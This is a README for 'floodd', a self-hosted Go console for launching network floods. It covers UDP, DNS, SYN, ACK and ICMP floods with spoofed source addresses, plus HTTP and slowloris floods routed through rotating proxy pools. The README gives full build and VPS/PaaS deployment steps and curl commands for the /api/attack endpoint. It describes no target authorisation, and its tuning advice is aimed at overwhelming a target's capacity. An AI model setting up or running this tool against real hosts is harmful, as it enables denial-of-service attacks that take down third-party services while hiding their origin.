# floodd

Single-binary network stress console for Linux. Go standard library only, no CGO, no runtime dependencies. One HTTP API, one embedded web UI, and up to 32 concurrent attack sessions — each with its own counters, rate limiter, sparkline, and log.

```
floodd -listen 127.0.0.1:8080 -token <secret>
```

Open `http://127.0.0.1:8080/` for the console.

## Features

- `udp`, `dns`, `syn`, `ack`, `icmp`, `http`, and `slowloris` methods
- Raw-socket methods with spoofed source addresses (`syn`, `ack`, `icmp`)
- HTTP keep-alive flood and slowloris with TLS, custom path, `Host`, and `User-Agent`
- Proxy pool shared by `http` and `slowloris`: HTTP, HTTPS, and SOCKS5
- Built-in proxy liveness checker — alive proxies are appended to the pool box
- Multi-session console: up to 32 running at once, 64 stopped sessions archived
- Per-session stats, sparkline, and log, all persisted browser-side across reloads
- `duration_s: 0` runs until stopped; sessions can be stopped one by one or all at once
- Proxy pool persisted server-side to a JSON state file
- Embeddable binary: the entire UI is compiled in
- Docker and Compose files included

## Quick start

Grab a release binary, or build it yourself:

```sh
CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o floodd .
./floodd -listen 127.0.0.1:8080
```

Then open `http://127.0.0.1:8080/`.

`syn`, `ack`, and `icmp` open raw sockets and need root or `CAP_NET_RAW`:

```sh
sudo setcap cap_net_raw+ep ./floodd
# or just run as root
```

## Build

Native build for the machine you are on:

```sh
CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o floodd .
```

Linux amd64 VPS (cross-compile from Termux or anywhere):

```sh
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o floodd-linux-amd64 .
```

Linux arm64 (Graviton, Ampere, Raspberry Pi):

```sh
GOOS=linux GOARCH=arm64 CGO_ENABLED=0 go build -trimpath -ldflags="-s -w" -o floodd-linux-arm64 .
```

Copy the binary over, `chmod +x`, run. Verified toolchain: Go 1.27.

Tagging `v*` triggers the release workflow, which builds `floodd-linux-amd64` and `floodd-linux-arm64` and attaches them to a GitHub release.

## Docker

Build and run with Compose:

```sh
cp .env.example .env      # optional, set FLOODD_TOKEN
docker compose up -d --build
docker compose logs -f
```

The console listens on `http://<host>:8080/`. The proxy pool persists in the `floodd-data` volume at `/data/floodd-state.json`; `docker compose down` keeps it, `docker compose down -v` wipes it.

`FLOODD_TOKEN` is read from the container environment by the entrypoint and appended as `-token`. Empty disables auth.

The entrypoint also honours `PORT` (injected by PaaS builders) and `FLOODD_LISTEN`; `FLOODD_STATE` overrides the state path. Precedence: explicit CLI args > `FLOODD_*` > `PORT` > defaults.

The image deliberately has **no `VOLUME` instruction** — Railway's builder rejects it. Persistence comes from mounting a volume at `/data` (Compose does this with `floodd-data`).

The image runs as root because `syn`, `ack`, and `icmp` open raw sockets; Compose grants `NET_RAW` explicitly. If you only use `udp`, `dns`, `http`, or `slowloris`, you can harden it — run as non-root, drop the capability, and either `chown` the volume or pass `-state ""`:

```yaml
    user: "65534:65534"
    cap_drop: [NET_RAW]
```

Bare image, no Compose:

```sh
docker build -t floodd .
docker run -d --name floodd -p 8080:8080 --cap-add NET_RAW \
  -v floodd-data:/data -e FLOODD_TOKEN=secret floodd
```

By default the image listens on `0.0.0.0:8080` and persists state in `/data`. Override the command to change flags:

```sh
docker run -d --name floodd -p 9090:9090 --cap-add NET_RAW \
  -v floodd-data:/data -e FLOODD_TOKEN=secret floodd \
  -listen 0.0.0.0:9090 -state /data/floodd-state.json
```

## Deploy to a VPS

### systemd, binary

```sh
sudo install -m 0755 floodd-linux-amd64 /usr/local/bin/floodd
sudo useradd --system --no-create-home --shell /usr/sbin/nologin floodd
sudo mkdir -p /var/lib/floodd
sudo chown floodd:floodd /var/lib/floodd
```

`/etc/systemd/system/floodd.service`:

```ini
[Unit]
Description=floodd network stress console
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
User=floodd
Group=floodd
ExecStart=/usr/local/bin/floodd -listen 0.0.0.0:8080 -token CHANGE_ME -state /var/lib/floodd/state.json
Restart=on-failure
RestartSec=2

# raw sockets for syn/ack/icmp without running as root
AmbientCapabilities=CAP_NET_RAW
CapabilityBoundingSet=CAP_NET_RAW

# hardening
NoNewPrivileges=yes
PrivateTmp=yes
PrivateDevices=yes
ProtectSystem=strict
ProtectHome=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectControlGroups=yes
RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX
RestrictNamespaces=yes
LockPersonality=yes
MemoryDenyWriteExecute=yes

[Install]
WantedBy=multi-user.target
```

```sh
sudo systemctl daemon-reload
sudo systemctl enable --now floodd
sudo journalctl -u floodd -f
```

`AmbientCapabilities=CAP_NET_RAW` lets the non-root service open raw sockets. Drop it if you only use proxy-backed or UDP/DNS methods.

### Docker Compose

```sh
git clone https://github.com/<you>/dd-go.git
cd dd-go
cp .env.example .env      # set FLOODD_TOKEN
docker compose up -d --build
```

Update later with `git pull && docker compose up -d --build`.

### Railway (or any Docker PaaS)

The repo ships a Dockerfile that Railway builds as-is. No `railway.json` is required.

1. **New Project → Deploy from GitHub repo** → pick `dd-go`.
2. Railway detects the `Dockerfile`; leave the builder on `Dockerfile`.
3. **Variables** — set `FLOODD_TOKEN` to a long random string. The entrypoint reads Railway's injected `PORT`, so the service listens on the routed port automatically.
4. **Networking → Generate Domain**, then open it. Paste the token into the UI's token bar when prompted.
5. **Volume (recommended)** — add a volume with mount path `/data`. Without it, the proxy pool and sessions are lost on every redeploy, because the container filesystem is ephemeral.
6. **Target port** — only needed if you override `PORT`/`FLOODD_LISTEN`; otherwise Railway routes to the port the app announces.

Caveats on shared PaaS hosts:

- `syn`, `ack`, and `icmp` need `CAP_NET_RAW`. PaaS sandboxes may not grant it; if those methods error with `operation not permitted`, use `udp`, `dns`, `http`, `slowloris`, or a proxy-backed method.
- Outbound throughput and packet rate are shared and often throttled. Cap PPS/threads conservatively; the console's live stats show what the host actually sustains.
- A public Railway domain terminates TLS for you. Keep `FLOODD_TOKEN` set — the service binds `0.0.0.0` on the platform.

Redeploy after a push: Railway rebuilds on every commit to the connected branch.

### Reverse proxy and TLS

Keep floodd on loopback and terminate TLS in front of it. nginx:

```nginx
server {
    listen 443 ssl http2;
    server_name floodd.example.com;

    ssl_certificate     /etc/letsencrypt/live/floodd.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/floodd.example.com/privkey.pem;

    client_max_body_size 10m;   # large proxy lists

    location / {
        proxy_pass http://127.0.0.1:8080;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
    }
}
```

Caddy equivalent:

```
floodd.example.com {
    reverse_proxy 127.0.0.1:8080
}
```

Then bind floodd to loopback (`-listen 127.0.0.1:8080`), set a `-token`, and only expose 443:

```sh
sudo ufw allow 443/tcp
sudo ufw enable
```

The console stores the API token in `localStorage`; the token bar appears automatically when the server rejects a request with `401`.

## Console

The UI has three panes. On wide screens they sit side by side; below 1200px they collapse to two columns; below 900px they become tabs (`control`, `proxies`, `live`).

**control** — target, port, method, duration, threads, PPS cap, payload size, and HTTP options. `start` creates a new session. `stop all` terminates every running session. Duration `0` or empty means unlimited.

**proxies** — paste one proxy per line and `apply proxies`. The check panel probes each line through a test target; alive proxies are appended to the pool box and still need `apply proxies` to take effect. The pool is shared by every session and persisted on the server.

**live** — session list with per-session stop buttons, live stats for the selected session, PPS sparkline over the last 60 seconds, a per-session log, and a console log. The session list survives a page reload; stopped sessions stay until `clear stopped` or a server restart.

## Configuration

| flag | default | meaning |
| --- | --- | --- |
| `-listen` | `127.0.0.1:8080` | HTTP listen address |
| `-token` | empty | bearer token for `/api/*`; empty disables auth |
| `-state` | `floodd-state.json` | proxy pool persistence file; empty disables |

If `-token` is empty and `-listen` is not a loopback address, the server logs a warning at startup.

In Docker, `FLOODD_TOKEN` is mapped to `-token` by the entrypoint.

## Methods

| method | transport | what it sends | proxy pool |
| --- | --- | --- | --- |
| `udp` | raw UDP, non-blocking sockets | random-payload datagrams, 4 sockets per thread | ignored |
| `dns` | UDP | DNS A queries with random TXID and random leading label | ignored |
| `syn` | raw IPv4/TCP | spoofed source IP/port, SYN, random seq | ignored |
| `ack` | raw IPv4/TCP | spoofed source IP/port, ACK, random seq/ack | ignored |
| `icmp` | raw ICMP | echo requests, random id/seq, 8-byte payload | ignored |
| `http` | TCP/TLS | keep-alive GET/POST with cache-buster, custom Host/UA | used |
| `slowloris` | TCP/TLS | partial headers, one keep-alive byte every 10–12s | used |

Targets must resolve to IPv4. `dns` defaults the port to 53 when `port` is 0; every other method needs an explicit 1..65535.

## API

All requests and responses are JSON. Unknown fields are rejected. Every `/api/*` route requires `Authorization: Bearer <token>` when `-token` is set.

```sh
TOKEN=changeme
BASE=http://127.0.0.1:8080
AUTH="Authorization: Bearer $TOKEN"
```

### Health

```sh
curl -s -H "$AUTH" $BASE/api/health
# {"ok":true}
```

### Proxies

Load the pool (one per line; blank clears it):

```sh
curl -s -H "$AUTH" -H 'Content-Type: application/json' \
  -d '{"text":"http://user:pass@10.0.0.1:3128\nsocks5://10.0.0.2:1080\n10.0.0.3:8080"}' \
  $BASE/api/proxies
# {"count":3,"invalid":0,"ok":true}
```

Read the pool size:

```sh
curl -s -H "$AUTH" $BASE/api/proxies
# {"count":3,"ok":true}
```

Accepted forms: `http://[user:pass@]host:port`, `https://[user:pass@]host:port`, `socks5://[user:pass@]host:port`, and bare `host:port` (treated as http). Lines that fail to parse are counted as `invalid`. Duplicates collapse. The pool is shared by every session.

Check proxy liveness (probes each line by opening a tunnel to the test target):

```sh
curl -s -H "$AUTH" -H 'Content-Type: application/json' \
  -d '{"text":"http://10.0.0.1:3128\nsocks5://10.0.0.2:1080","target":"1.1.1.1:443","timeout_ms":6000}' \
  $BASE/api/proxies/check
# {"ok":true,"alive":1,"dead":1,"invalid":0,"results":[{"line":"http://10.0.0.1:3128","alive":true},
#  {"line":"socks5://10.0.0.2:1080","alive":false,"error":"dial tcp ..."}]}
```

`target` defaults to `1.1.1.1:443`; `timeout_ms` is 500..30000 (default 6000). Probes run 32 at a time. The console adds alive lines to the pool box, which still needs `apply proxies` to take effect.

### Attack

```sh
curl -s -H "$AUTH" -H 'Content-Type: application/json' \
  -d '{"target":"203.0.113.10","port":80,"method":"http","duration_s":30,"threads":100,"pps":0,"payload_size":0,"use_tls":false,"http_method":"GET","path":"/","host_header":"","user_agent":""}' \
  $BASE/api/attack
# {"ok":true,"id":"a1b2c3d4"}
```

Every start creates a session with its own counters, limiter, and logs. Up to 32 run at once; a 33rd returns HTTP 409:

```json
{"ok":false,"error":"too many concurrent sessions"}
```

Field rules:

- `target` — hostname or IPv4 literal, required
- `port` — 1..65535, 0 means 53 for `dns` only
- `method` — `udp`, `dns`, `syn`, `ack`, `icmp`, `http`, `slowloris`
- `duration_s` — `0` (or omitted) runs until stopped; otherwise 1..3600 and auto-stops when reached
- `threads` — 1..1000, or 1..10000 for `slowloris`
- `pps` — global cap, `0` disables the limiter
- `payload_size` — 1..65507 for `udp`, default 1024; ignored elsewhere
- `use_tls` — wrap `http` and `slowloris` in TLS (certificate verification is disabled)
- `http_method` — `GET` or `POST` for `http`
- `path` — request path, a leading `/` is added if missing
- `host_header` — overrides the `Host` header
- `user_agent` — overrides the default Chrome UA

### Stop

Stop one session, or every session when `id` is empty/absent:

```sh
curl -s -H "$AUTH" -H 'Content-Type: application/json' -d '{"id":"a1b2c3d4"}' $BASE/api/stop
curl -s -H "$AUTH" -X POST $BASE/api/stop
# {"ok":true}
```

### Sessions

List active and archived sessions, oldest first:

```sh
curl -s -H "$AUTH" $BASE/api/sessions
```

```json
{"ok":true,"max":32,"sessions":[{"id":"a1b2c3d4","running":true,"method":"http",
 "target":"203.0.113.10","port":80,"duration_s":30,"elapsed_s":12,"sent":4211,
 "bytes":913442,"errors":0,"active":97,"pps":350,"bps":74210,
 "started_ms":1764820800000}]}
```

Stopped sessions carry `"running":false` and `"stopped_ms"`. The archive keeps the last 64 stopped sessions.

Clear every archived session, or one by id:

```sh
curl -s -H "$AUTH" -H 'Content-Type: application/json' -d '{"id":""}' $BASE/api/sessions/clear
# {"cleared":2,"ok":true}
```

Clearing a running session returns HTTP 400 `{"ok":false,"error":"session not found or still running"}`.

### Stats

Aggregates every running session:

```sh
curl -s -H "$AUTH" $BASE/api/stats
# {"running":true,"method":"http","target":"203.0.113.10","elapsed_s":12,
#  "sent":4211,"bytes":913442,"errors":0,"active":97,"pps":350,"bps":74210}
```

`pps` and `bps` are measured over the last one-second window. `bytes` counts bytes handed to the socket for raw methods and approximate request bytes for `http`/`slowloris`.

## Persistence

- Server: the proxy pool is written to the `-state` file on every apply and restored on startup. Sessions are not persisted.
- Browser: the proxy box, check panel, console log, and session list (with per-session logs and sparkline history) live in `localStorage`. A reload restores them and re-syncs running sessions from `/api/sessions`.

## Performance and tuning

The engine is shared-nothing per worker; pps is limited by your NIC, uplink, and kernel. A 1 Gbps line saturates around 1.4 Mpps of minimum-size UDP frames, and the Go runtime will hit its own ceiling before that on most VPS hosts. Tune `threads` and `pps` against the target's capacity, not the box's.

- Raw methods are bound by socket setup cost per thread; start at 50–200 threads.
- `http`/`slowloris` are bound by file descriptors (`ulimit -n`) and remote keep-alive limits.
- Use `pps` to keep a session inside a bandwidth budget instead of lowering `threads`.

Raise the fd limit for the service when running many HTTP sessions:

```ini
# in the [Service] section
LimitNOFILE=1048576
```

## Troubleshooting

| symptom | cause / fix |
| --- | --- |
| `401 {"ok":false,"error":"unauthorized"}` | wrong or missing `-token`; paste it in the token bar |
| `operation not permitted` on `syn`/`ack`/`icmp` | no raw socket permission; run as root, `setcap cap_net_raw+ep`, or systemd `AmbientCapabilities=CAP_NET_RAW` |
| `too many concurrent sessions` | 32 already running; stop one first |
| `listen tcp ...: bind: address already in use` | another process owns the port; change `-listen` |
| proxy pool empty after restart | `-state` unwritable or empty; check the path and permissions |
| proxy check reports every proxy dead | the test target is unreachable from those proxies; try `1.1.1.1:443` |
| attack stops at the duration | `duration_s` was set; use `0` for unlimited |
| UI shows tabs instead of panes | viewport is under 900 CSS px; widen the window |
| `invalid JSON: unknown field ...` | the API rejects unknown fields; remove or rename it |

## Project layout

```
main.go                 flags, HTTP API, embedded web UI
internal/engine/
  engine.go             session manager, per-session counters, rate sampler, limiter
  packet.go             IPv4/TCP/UDP/ICMP builders and checksums
  udp.go                udp and dns workers
  raw.go                syn, ack, icmp raw sockets
  http.go               keep-alive HTTP flood
  slowloris.go          partial-header connections
  proxy.go              proxy parsing, pool, HTTP CONNECT and SOCKS5 dialers
web/                    embedded console (index.html, app.js, style.css)
docker/entrypoint.sh    maps FLOODD_TOKEN to -token
Dockerfile
docker-compose.yml
.github/workflows/      CI and tagged release builds
```
